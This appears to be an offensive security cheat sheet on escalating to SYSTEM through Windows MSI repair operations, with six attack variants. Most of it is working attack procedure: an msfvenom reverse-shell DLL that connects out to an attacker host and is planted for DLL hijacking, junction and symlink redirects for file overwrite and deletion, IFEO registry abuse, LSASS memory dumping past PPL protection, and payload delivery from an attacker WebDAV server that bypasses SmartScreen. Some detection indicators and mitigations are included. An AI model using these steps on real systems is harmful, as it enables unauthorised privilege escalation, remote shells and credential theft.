# Windows MSI Installer LPE

MSI repair ops run as `NT AUTHORITY\SYSTEM` even when triggered by low-priv users. `msiserver` auto-elevates for repair/maintenance/update. Exploit paths:

1. **Interactive UI hijack**: Custom Actions spawning visible consoles → SYSTEM shell via file dialog pivot
2. **DLL hijacking**: Custom Actions from user-writable dirs → plant malicious DLL in search path
3. **Symlink/junction redirect**: Permissive DACLs on install dir → replace subdirs w/ NTFS junctions → redirect SYSTEM file writes
4. **Device map redirection**: `msiexec` reads MSI impersonating user, performs registry ops as SYSTEM → redirect session device map → substitute MSI → arb registry keys as SYSTEM
5. **LSASS PPL bypass via BYOVDLL**: Load vulnerable DLL into LSASS via KeyIso → re-expose patched PPL bypass
6. **Mark-of-the-Web bypass via WebDAV**: Files from WebDAV via Explorer get no `Zone.Identifier` ADS → SmartScreen-bypassed exec

---

## Indicators

- MSI packages in `C:\Windows\Installer\` (random filenames)
- Custom Actions type 34 or 50 launching console apps
- Deferred Custom Actions without `msidbCustomActionTypeNoImpersonate` — run as SYSTEM
- Custom Actions executing from `C:\Windows\Temp`, `C:\ProgramData`, or user-writable paths
- Install dirs under `C:\Program Files` with `BUILTIN\Users` write/modify DACLs
- Event Log Application Event ID 11728 from non-admin (MSI repair by standard user)
- ProcMon: processes loading DLLs `NAME NOT FOUND` from user-writable paths during `msiexec`

```powershell
wmic product get Name,IdentifyingNumber
Get-ChildItem "C:\Windows\Installer\" -Filter "*.msi"
```

```cmd
icacls "C:\Program Files (x86)\<Vendor>\<Product>" /T
REM Look for BUILTIN\Users or Everyone with (W), (M), or (F)
```

ProcMon filter:
```
Process Name contains "msiexec"
Operation is CreateFile OR LoadImage
Path begins with "C:\Windows\Temp" OR "C:\ProgramData" OR "C:\Users"
User is "NT AUTHORITY\SYSTEM"
Result is "NAME NOT FOUND"
```

---

## Variant 1: Interactive Console Window Hijack

MSI repair Custom Actions invoking console programs (`net.exe`, `taskkill.exe`) spawn `conhost.exe` → visible cmd window as SYSTEM. Desktop access + freeze + pivot via file dialog.

Requirements: low-priv user, GUI/desktop access (RDP), Firefox or Chrome closed.

```
1. Close Firefox/Chrome fully
2. msiexec.exe /fa "C:\Windows\Installer\<cached>.msi"
3. Highlight text in console (freezes via selection mode)
4. Right-click title bar → Properties → click hyperlink
5. SYSTEM has no default browser → prompted to select one
6. Browser → File → Print → Save as PDF → File Explorer as SYSTEM
7. Navigate to cmd.exe → right-click → Open → SYSTEM shell
```

Use SetOpLock to extend interaction window:
```
SetOpLock.exe "C:\path\to\file\accessed\during\repair.exe" r
```

```cmd
msiexec.exe /fa "C:\Windows\Installer\<cached>.msi"
msiexec /fv C:\path\to\application.msi
```

Mitigation: Use `WixQuietExec` for Custom Actions — suppresses console window.

---

## Variant 2: DLL Hijacking via MSI Repair Custom Actions

Custom Actions executing from `C:\Windows\Temp` subfolders inherit Authenticated Users write → pre-place malicious DLL → repair loads as SYSTEM.

```powershell
# ProcMon: User=SYSTEM, Operation=LoadImage, Result=NAME NOT FOUND, Path starts C:\Windows\Temp

msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=4444 -f dll -o CRYPTSP.dll
copy CRYPTSP.dll "C:\Windows\Temp\<CustomActionSubDir>\CRYPTSP.dll"
msiexec.exe /fa "C:\Windows\Installer\<cached>.msi"
```

User-writable dirs: `C:\Windows\Temp`, `C:\ProgramData`, `C:\`, `C:\Users\<username>\*`

---

## Variant 3: Symlink/Junction Redirect via Permissive DACL

Permissive DACLs on install dir → delete subdir → NTFS junction → `\RPC Control`. Object manager symlinks redirect SYSTEM file writes during repair.

**Arbitrary File Overwrite:**
```
1. Kill target app processes
2. Identify subdir repair will write into (e.g. Engine\Binaries\Win32)
3. Delete subdir (permissive DACL)
4. Create NTFS junction: Win32 -> \RPC Control
5. Create symlink: \RPC Control\msvcp140_2.dll -> C:\Windows\System32\License.rtf
6. msiexec /f {PRODUCT-GUID}
7. On error → click Retry → SYSTEM overwrites License.rtf
```

**Arbitrary File Deletion (rollback):** Click Cancel instead of Retry → MSI rolls back, deleting redirected target as SYSTEM.

File primitive escalation:
```
Overwrite → DLL loaded by SYSTEM service, DiagHub DLL path
Delete → WER abuse, service binary replacement
```

---

## Variant 4: Device Map Redirection — SYSTEM Registry Write

`msiexec.exe` reads MSI while impersonating user (user's device map), performs registry ops as SYSTEM. Redirect session device map → `msiexec` reads modified MSI → arb registry as SYSTEM. Combined w/ IFEO → SYSTEM code exec.

```powershell
# Step 1: Create registry symlink to shorten path (must match original length)
$RegSymlink = [NtApiDotNet.NtKey]::CreateSymbolicLink(
    "\Registry\Machine\SOFTWARE\Microsoft\Tracing\a\abcdefghijklmnop",
    $null,
    "\REGISTRY\Machine\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options"
)
# Binary-patch MSI: replace registry path with symlinked path
# Value written: Debugger = C:\x\z.exe (attacker payload)
```

```csharp
// Redirect session device map — new processes follow redirected C:
bool SetProcessDeviceMap(HANDLE hDir, HANDLE hProc = GetCurrentProcess()) {
    PROCESS_DEVICEMAP_INFORMATION DeviceMap = { hDir };
    NTSTATUS status = NtSetInformationProcess(hProc,
        ProcessDeviceMap, &DeviceMap, sizeof(DeviceMap));
    return status == 0;
}
```

```powershell
msiexec /fv {PRODUCT-GUID}
# msiexec reads patched MSI via redirected device map → creates IFEO key as SYSTEM
# Crash any process → WerFault.exe → IFEO redirects to payload → SYSTEM shell
```

Detection indicators: `NtSetInformationProcess(ProcessDeviceMap)` calls from user processes, object symlink creation in `\RPC Control`, registry symlink creation under `HKLM\SOFTWARE\Microsoft\Tracing`.

---

## Variant 5: LSASS PPL Bypass via BYOVDLL

LSA Protection blocks `PROCESS_VM_READ` to LSASS. Load vulnerable DLL via CNG Key Isolation (KeyIso) → LSASS loads as PPL-trusted module → re-introduce patched vuln → memory dump from inside.

Requirements: local admin, target Windows w/ `RunAsPPL`.

```
1. ProcMon: identify DLLs loaded by KeyIso during init (filter lsass.exe startup, LoadImage)
2. Find writable DLL in KeyIso search path
3. Replace with crafted version
4. sc stop KeyIso && sc start KeyIso → LSASS loads attacker DLL as PPL-trusted

From inside LSASS PPL DLL (DllMain):
  NtAllocateVirtualMemory, NtWriteVirtualMemory, CreateThread available
  Enumerate LSASS memory → RtlCopyMemory → NtWriteFile to dump
  Analyze offline: sekurlsa::minidump lsass.dmp
```

---

## Variant 6: Copy2Pwn — Mark-of-the-Web Bypass via WebDAV

Files copied from WebDAV via Explorer do NOT get `Zone.Identifier` ADS → no SmartScreen warning.

```powershell
# Verify MotW absence after WebDAV copy:
Get-Item .\payload.exe -Stream *
# No Zone.Identifier stream → MotW bypassed → direct exec without SmartScreen
```

Delivery: UNC email links (`file://attacker-server/share/payload.exe`), HTML links to WebDAV, Office macros. Multi-stage: `.url` → WebDAV-hosted `.lnk` → WebDAV-hosted payload.

---

## Key Takeaways

- MSI repair = universal LPE surface: any installed MSI w/ Custom Actions running as SYSTEM; covers most third-party software
- Multiple paths share same root: UI hijack, DLL hijack, symlink/junction, device map — all = SYSTEM file ops during user-triggered repair
- Permissive DACLs on install dirs = most common foothold; `BUILTIN\Users` write to Program Files → junction/symlink redirect
- Device map redirection = reusable primitive: any service reading user-influenced files under impersonation then acting at full priv
- File primitives chain to code exec via DLL hijack, IFEO abuse, installer rollback
- BYOVDLL bypasses PPL by reverting code paths to older vulnerable DLL
- MotW stripping via WebDAV = delivery-layer evasion; chains w/ MSI LPE for SmartScreen-bypassed payload
